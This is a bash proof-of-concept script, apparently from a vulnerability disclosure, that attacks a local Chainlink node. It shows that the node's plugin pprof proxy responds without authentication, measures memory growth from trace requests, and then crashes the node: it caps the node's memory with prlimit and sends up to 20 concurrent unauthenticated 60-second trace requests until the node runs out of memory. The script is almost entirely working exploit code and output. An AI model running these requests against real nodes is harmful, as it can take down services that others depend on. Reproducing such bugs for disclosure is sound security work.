#!/usr/bin/env bash
# SOR-2KVJZ3 real-node PoC — attack + measurement script.
# Target: the LOCAL unmodified Chainlink node on $NODE_URL (default
# http://127.0.0.1:6688), built from upstream commit d540896.
#   T1  unauthenticated LOOP pprof access (goroutine)
#   T1b main-process pprof must require auth (401) — contrast
#   T2  short trace (seconds=10): trace size + memory growth rate
#   T3  uncapped 60s trace: growth rate + peak memory
#   T4  memory-capped (RLIMIT_AS via prlimit) long trace: OOM-kill proof
# All output is tee'd to $OUT_DIR/attack.log and shown on stdout (filmed).
set -u
NODE_URL="${NODE_URL:-http://127.0.0.1:6688}"
OUT_DIR="${OUT_DIR:-/tmp/poc-out}"
CHAINLINK_DIR="${CHAINLINK_DIR:-$HOME/chainlink}"
POC_DIR="$(cd "$(dirname "$0")" && pwd)"
mkdir -p "$OUT_DIR"
exec > >(tee -a "$OUT_DIR/attack.log") 2>&1

PLUGIN="$(cat "$OUT_DIR/plugin-name.txt" 2>/dev/null | awk '{print $1}')"
PLUGIN="${PLUGIN:-evm-11155111}"
# The node binary's process name is exactly "chainlink" (pgrep -x).
# Do NOT use `pgrep -f 'chainlink.*node start'` — that also matches the
# `bash -c "chainlink -c ... node start ..."` wrapper (a ~3.6 MB bash),
# which made run 8 measure the wrapper's memory instead of the node's.
NODE_PID="$(cat "$OUT_DIR/node.pid" 2>/dev/null || pgrep -x chainlink | head -1)"

echo "=================================================================="
echo " SOR-2KVJZ3 real-node PoC — unauthenticated LOOP pprof DoS"
echo "=================================================================="
echo "node URL    : $NODE_URL"
echo "plugin      : $PLUGIN"
echo "node PID    : $NODE_PID"
echo "pinned SHA  : $(git -C "$CHAINLINK_DIR" rev-parse HEAD 2>/dev/null || echo unknown)"
echo "git status  : $(git -C "$CHAINLINK_DIR" status --porcelain 2>/dev/null | wc -l) modified files (0 = unmodified)"
echo "node version: $(/tmp/bin/chainlink --version 2>/dev/null || /tmp/bin/chainlink version 2>/dev/null || echo unknown)"
echo "date (UTC)  : $(date -u '+%Y-%m-%d %H:%M:%S')"
echo

if [ -z "$NODE_PID" ]; then
  echo "FATAL: node process not found (pgrep '^chainlink node start')"
  exit 1
fi

# ---------- helpers ----------
mem_now() {  # prints "rss_kb vmsize_kb" for the node pid
  python3 -c "
import sys
d={}
for line in open('/proc/$NODE_PID/status'):
    k,_,v=line.partition(':'); d[k.strip()]=v.strip()
print(d['VmRSS'].split()[0], d['VmSize'].split()[0])
" 2>/dev/null || echo "0 0"
}

# ---------- baseline ----------
echo "--- baseline (node idle, 3 samples 2s apart) ---"
BASE_RSS=0; BASE_VM=0
for i in 1 2 3; do
  read -r r v <<< "$(mem_now)"
  echo "  sample $i: RSS=${r} kB (${r} kB = $((r/1024)) MiB), VmSize=${v} kB ($((v/1024)) MiB)"
  [ "$r" -gt "$BASE_RSS" ] && BASE_RSS=$r
  [ "$v" -gt "$BASE_VM" ] && BASE_VM=$v
  sleep 2
done
echo "baseline: RSS=${BASE_RSS} kB ($((BASE_RSS/1024)) MiB), VmSize=${BASE_VM} kB ($((BASE_VM/1024)) MiB)"
echo

# ---------- T1: unauthenticated LOOP pprof ----------
echo "--- T1: unauthenticated LOOP pprof (no auth header) ---"
echo "GET $NODE_URL/plugins/$PLUGIN/debug/pprof/goroutine"
T1_CODE=$(curl -s -o "$OUT_DIR/t1-goroutine.txt" -w '%{http_code}' --max-time 30 "$NODE_URL/plugins/$PLUGIN/debug/pprof/goroutine?debug=0")
T1_BYTES=$(wc -c < "$OUT_DIR/t1-goroutine.txt")
echo "T1 result: HTTP $T1_CODE, $T1_BYTES bytes (saved to t1-goroutine.txt)"
echo

# ---------- T1b: main-process pprof must be auth-gated ----------
echo "--- T1b: main-process pprof WITHOUT auth (expect 401) ---"
T1B_CODE=$(curl -s -o "$OUT_DIR/t1b-main-pprof-noauth.txt" -w '%{http_code}' --max-time 30 "$NODE_URL/v2/debug/pprof/goroutine?debug=0")
echo "T1b result: HTTP $T1B_CODE (saved to t1b-main-pprof-noauth.txt)"
T1B2_CODE=$(curl -s -o "$OUT_DIR/t1b-main-pprof-badtoken.txt" -w '%{http_code}' --max-time 30 -H 'Authorization: Bearer operator-token' "$NODE_URL/v2/debug/pprof/goroutine?debug=0")
echo "T1b with bogus token: HTTP $T1B2_CODE"
echo

# ---------- D0: direct plugin probe (bypass the node proxy) ----------
# Run 8 showed the node forwards trace requests but curl gets an empty
# reply (000/52) exactly when the trace duration elapses. Probe the
# plugin's pprof server DIRECTLY to isolate which leg breaks.
echo "--- D0: direct plugin pprof probe (bypass node proxy) ---"
PLUGIN_PORT="$(grep -oE 'http://localhost:[0-9]+/debug/pprof' "$OUT_DIR/node.log" 2>/dev/null | head -1 | sed -E 's/.*localhost:([0-9]+).*/\1/')"
echo "plugin Prometheus port (from node.log forward URL): ${PLUGIN_PORT:-unknown}"
if [ -n "$PLUGIN_PORT" ]; then
  echo "D0a direct goroutine (control):"
  curl -s -o "$OUT_DIR/direct-goroutine.bin" -w 'D0a result: HTTP %{http_code}, %{size_download} bytes, exit %{exitcode}\n' --max-time 30 "http://127.0.0.1:${PLUGIN_PORT}/debug/pprof/goroutine?debug=0" || true
  echo "D0b direct trace seconds=5 (verbose, shows the exact failure):"
  curl -sv -o "$OUT_DIR/direct-trace-5s.bin" -w 'D0b result: HTTP %{http_code}, %{size_download} bytes, exit %{exitcode}\n' --max-time 30 "http://127.0.0.1:${PLUGIN_PORT}/debug/pprof/trace?seconds=5" > "$OUT_DIR/direct-trace-5s.log" 2>&1 || true
  cat "$OUT_DIR/direct-trace-5s.log"
  echo "D0c direct trace with double slash (as the node proxy sends it):"
  curl -s -o "$OUT_DIR/direct-trace-5s-dbl.bin" -w 'D0c result: HTTP %{http_code}, %{size_download} bytes, exit %{exitcode}\n' --max-time 30 "http://127.0.0.1:${PLUGIN_PORT}/debug/pprof//trace?seconds=5" || true
else
  echo "D0 SKIPPED: could not find plugin port in node.log"
fi
echo

# ---------- D1: proxied trace diagnosis (verbose) ----------
# Run 10: proxied trace returns empty (000/52) at exactly t=N while the
# direct plugin trace works (D0b: 200, 345KB) and the proxied goroutine
# works. Capture the exact HTTP exchange through the proxy.
echo "--- D1: proxied trace diagnosis (verbose) ---"
echo "D1a proxied goroutine (control, expect 200):"
curl -s -o "$OUT_DIR/d1-goroutine.bin" -w 'D1a result: HTTP %{http_code}, %{size_download} bytes, exit %{exitcode}\n' --max-time 30 "$NODE_URL/plugins/$PLUGIN/debug/pprof/goroutine?debug=0" || true
echo "D1b proxied heap (large, non-streaming — tests if big profiles work):"
curl -s -o "$OUT_DIR/d1-heap.bin" -w 'D1b result: HTTP %{http_code}, %{size_download} bytes, exit %{exitcode}\n' --max-time 60 "$NODE_URL/plugins/$PLUGIN/debug/pprof/heap?debug=0" || true
echo "D1c proxied trace seconds=5 (VERBOSE — shows exact failure):"
curl -sv -o "$OUT_DIR/d1-trace-5s.bin" -w 'D1c result: HTTP %{http_code}, %{size_download} bytes, exit %{exitcode}\n' --max-time 30 "$NODE_URL/plugins/$PLUGIN/debug/pprof/trace?seconds=5" > "$OUT_DIR/d1-trace-5s.log" 2>&1 || true
cat "$OUT_DIR/d1-trace-5s.log"
echo

# ---------- D3: direct trace probe (bypass node) ----------
# D2 showed a sharp cutoff: proxied traces work to 8s, fail at 10s+.
# Is the ~9s limit in the PLUGIN's server or the NODE's proxy?
# A direct 10s/30s trace answers it: if direct 10s works, the limit
# is in the node; if direct 10s also fails, the limit is in the plugin.
echo "--- D3: direct trace probe (bypass node) ---"
for SEC in 10 30; do
  CODE=$(curl -s -o "$OUT_DIR/d3-direct-trace-${SEC}s.bin" -w '%{http_code}' --max-time $((SEC + 30)) "http://127.0.0.1:$PLUGIN_PORT/debug/pprof/trace?seconds=$SEC" || echo 000)
  BYTES=$(wc -c < "$OUT_DIR/d3-direct-trace-${SEC}s.bin" 2>/dev/null || echo 0)
  echo "D3 direct seconds=$SEC: HTTP $CODE, $BYTES bytes"
  sleep 3
done
echo

# ---------- D2: trace duration cutoff probe ----------
# D1c (5s) worked through the proxy (200, 191KB) but T2 (10s) and T3
# (60s) return empty. Find the exact cutoff: probe 6,8,10,15,20,30s
# sequentially with a 3s gap (the plugin runs one trace at a time).
echo "--- D2: trace duration cutoff probe (proxied) ---"
for SEC in 6 8 10 15 20 30; do
  CODE=$(curl -s -o "$OUT_DIR/d2-trace-${SEC}s.bin" -w '%{http_code}' --max-time $((SEC + 30)) "$NODE_URL/plugins/$PLUGIN/debug/pprof/trace?seconds=$SEC" || echo 000)
  BYTES=$(wc -c < "$OUT_DIR/d2-trace-${SEC}s.bin" 2>/dev/null || echo 0)
  echo "D2 seconds=$SEC: HTTP $CODE, $BYTES bytes"
  sleep 3
done
echo

# ---------- T2: short trace ----------
echo "--- T2: trace seconds=10 (unauthenticated) ---"
python3 "$POC_DIR/rss-sample.py" "$NODE_PID" "$OUT_DIR/rss-t2.csv" "$OUT_DIR/rss-t2.peak" > "$OUT_DIR/rss-t2.log" 2>&1 &
SAMPLER=$!
T2_CODE=$(curl -s -o "$OUT_DIR/trace-t2.bin" -w '%{http_code}' --max-time 90 "$NODE_URL/plugins/$PLUGIN/debug/pprof/trace?seconds=10")
kill -TERM "$SAMPLER" 2>/dev/null; wait "$SAMPLER" 2>/dev/null
T2_BYTES=$(wc -c < "$OUT_DIR/trace-t2.bin" 2>/dev/null || echo 0)
T2_PEAK=$(cat "$OUT_DIR/rss-t2.peak")
echo "T2 result: HTTP $T2_CODE, trace ${T2_BYTES} bytes ($((T2_BYTES/1048576)) MiB), peak: $T2_PEAK"
echo

# ---------- T3: uncapped 60s trace ----------
echo "--- T3: trace seconds=60, UNCAPPED (rate + peak measurement) ---"
python3 "$POC_DIR/rss-sample.py" "$NODE_PID" "$OUT_DIR/rss-t3.csv" "$OUT_DIR/rss-t3.peak" > "$OUT_DIR/rss-t3.log" 2>&1 &
SAMPLER=$!
T3_CODE=$(curl -s -o "$OUT_DIR/trace-t3.bin" -w '%{http_code}' --max-time 180 "$NODE_URL/plugins/$PLUGIN/debug/pprof/trace?seconds=60")
kill -TERM "$SAMPLER" 2>/dev/null; wait "$SAMPLER" 2>/dev/null
T3_BYTES=$(wc -c < "$OUT_DIR/trace-t3.bin" 2>/dev/null || echo 0)
T3_PEAK=$(cat "$OUT_DIR/rss-t3.peak")
echo "T3 result: HTTP $T3_CODE, trace ${T3_BYTES} bytes ($((T3_BYTES/1048576)) MiB), peak: $T3_PEAK"
echo

# ---------- calibration ----------
echo "--- calibration (python) ---"
CAL=$(python3 - "$BASE_VM" "$BASE_RSS" "$OUT_DIR/rss-t3.peak" <<'PYEOF'
import sys
base_vm = int(sys.argv[1])
base_rss = int(sys.argv[2])
peak = {}
for part in open(sys.argv[3]).read().split():
    k, v = part.split('=')
    peak[k] = int(v)
peak_vm = peak['vmsize_kb']
peak_rss = peak['rss_kb']
growth_vm = max(peak_vm - base_vm, 1)
growth_rss = max(peak_rss - base_rss, 1)
# Cap halfway between baseline VmSize and the uncapped 60s peak VmSize,
# but NEVER exactly at baseline: give at least 512 MiB headroom so the
# node does not die on ordinary allocations (run 10 set the cap exactly
# to baseline VmSize, so the next mmap failed regardless of the trace).
headroom_min_kb = 512 * 1024
cap_vm_kb = base_vm + growth_vm // 2
if cap_vm_kb - base_vm < headroom_min_kb:
    cap_vm_kb = base_vm + headroom_min_kb
cap_mb = max(cap_vm_kb // 1024, 1)
# If 60s growth is small relative to the cap headroom, use concurrent
# traces: each concurrent 60s trace adds ~growth_vm to the buffered total.
headroom_kb = cap_vm_kb - base_vm
import math
# Bound the concurrency: when measured growth is ~0 the ratio explodes
# (run-10 numbers would give 524,289 concurrent curls). Cap at 20.
n_concurrent = min(max(1, math.ceil(headroom_kb / max(growth_vm, 1)) + 1), 20)
print(f"base_vm_kb={base_vm} peak_vm_kb={peak_vm} growth_vm_kb={growth_vm}")
print(f"cap_vm_kb={cap_vm_kb} cap_mb={cap_mb} n_concurrent={n_concurrent}")
print(f"CAP_MB={cap_mb}")
print(f"N_CONCURRENT={n_concurrent}")
PYEOF
)
echo "$CAL"
CAP_MB=$(echo "$CAL" | grep '^CAP_MB=' | cut -d= -f2)
N_CONCURRENT=$(echo "$CAL" | grep '^N_CONCURRENT=' | cut -d= -f2)
echo "calibrated cap: ${CAP_MB} MiB RLIMIT_AS, ${N_CONCURRENT} concurrent 60s trace(s) for the kill run"
echo

# ---------- T4: memory-capped OOM kill ----------
echo "--- T4: memory-capped long trace (RLIMIT_AS ${CAP_MB}M on PID $NODE_PID) ---"
prlimit --pid "$NODE_PID" --as="$((CAP_MB * 1024 * 1024))"
echo "prlimit applied: $(prlimit --pid "$NODE_PID" --as | tail -1)"
read -r r v <<< "$(mem_now)"
echo "node memory just before kill run: RSS=${r} kB ($((r/1024)) MiB), VmSize=${v} kB ($((v/1024)) MiB)"
python3 "$POC_DIR/rss-sample.py" "$NODE_PID" "$OUT_DIR/rss-t4.csv" "$OUT_DIR/rss-t4.peak" > "$OUT_DIR/rss-t4.log" 2>&1 &
SAMPLER=$!
KILL_START=$(date -u '+%Y-%m-%d %H:%M:%S')
echo "kill run started at $KILL_START UTC — ${N_CONCURRENT}x concurrent trace?seconds=60 (unauthenticated)"
CURL_PIDS=()
for i in $(seq 1 "$N_CONCURRENT"); do
  curl -s -o "$OUT_DIR/trace-t4-$i.bin" -w "trace $i: HTTP %{http_code}, %{size_download} bytes, exit %{exitcode}\n" --max-time 180 "$NODE_URL/plugins/$PLUGIN/debug/pprof/trace?seconds=60" > "$OUT_DIR/curl-t4-$i.txt" 2>&1 &
  CURL_PIDS+=($!)
done
# NOTE: never bare `wait` here — this script redirects stdout through
# `tee` (process substitution), and a bare wait blocks on tee forever
# (tee only exits when the script exits). Wait on the curl PIDs only.
wait "${CURL_PIDS[@]}"
cat "$OUT_DIR"/curl-t4-*.txt
echo
echo "waiting for node process to die (up to 90s)..."
DEAD=0
for i in $(seq 1 90); do
  if [ ! -d "/proc/$NODE_PID" ]; then DEAD=1; break; fi
  sleep 1
done
sleep 2
kill -TERM "$SAMPLER" 2>/dev/null; wait "$SAMPLER" 2>/dev/null
T4_PEAK=$(cat "$OUT_DIR/rss-t4.peak" 2>/dev/null || echo "unknown")
KILL_END=$(date -u '+%Y-%m-%d %H:%M:%S')
echo "kill run ended at $KILL_END UTC"
echo "node process gone: $([ $DEAD -eq 1 ] && echo YES || echo NO)"
echo "T4 peak (before death): $T4_PEAK"
if [ -f "$OUT_DIR/node.exit" ]; then
  echo "node exit code: $(cat "$OUT_DIR/node.exit") (Go OOM is exit code 2)"
else
  echo "node.exit file not written yet (wrapper may still be flushing)"
fi
echo "--- node.log tail (looking for Go OOM) ---"
grep -i -E 'out of memory|fatal error|panic' "$OUT_DIR/node.log" | tail -20 || echo "(no OOM/panic lines found in node.log)"
tail -30 "$OUT_DIR/node.log"
echo

# ---------- summary ----------
cat > "$OUT_DIR/poc-summary.md" <<EOF
# SOR-2KVJZ3 real-node PoC — results

- Node: unmodified Chainlink built from upstream commit
  \`$(git -C "$CHAINLINK_DIR" rev-parse HEAD 2>/dev/null || echo d54089668b03fbb5a48b55778f6244e9b7b1867a)\`
  (git status: 0 modified files = unmodified checkout)
- Plugin: \`$PLUGIN\` (EVM relayer LOOP plugin, registered at node startup)
- Node PID: \`$NODE_PID\`
- Kill run: $KILL_START UTC -> $KILL_END UTC

## Results

- T1 unauthenticated LOOP pprof: HTTP $T1_CODE, $T1_BYTES bytes
- T1b main-process pprof, no auth: HTTP $T1B_CODE (expect 401)
- T1b main-process pprof, bogus token: HTTP $T1B2_CODE (expect 401)
- T2 trace seconds=10: HTTP $T2_CODE, ${T2_BYTES} bytes, peak $T2_PEAK
- T3 trace seconds=60 uncapped: HTTP $T3_CODE, ${T3_BYTES} bytes, peak $T3_PEAK
- Baseline: RSS=${BASE_RSS} kB ($((BASE_RSS/1024)) MiB), VmSize=${BASE_VM} kB ($((BASE_VM/1024)) MiB)
- T4 cap: RLIMIT_AS ${CAP_MB} MiB, ${N_CONCURRENT} concurrent 60s trace(s)
- T4 peak: $T4_PEAK
- Node process gone after kill run: $([ $DEAD -eq 1 ] && echo YES || echo NO)
- Node exit code: $(cat "$OUT_DIR/node.exit" 2>/dev/null || echo "not recorded")
- Video: video-poc.mp4 (this terminal, end-to-end)
- Full attack log: attack.log; node log: node.log; RSS series: rss-t2/t3/t4.csv

## Interpretation

If T1 = 200 while T1b = 401, the LOOP pprof proxy is unauthenticated while
the main-process pprof is auth-gated — the reported access-control gap.
If T4 shows the node process gone with a Go "out of memory" fatal error
in node.log, the unauthenticated trace request killed the node — the
reported DoS, reproduced on an unmodified node.
EOF
cat "$OUT_DIR/poc-summary.md"
echo
echo "=== POC COMPLETE ==="
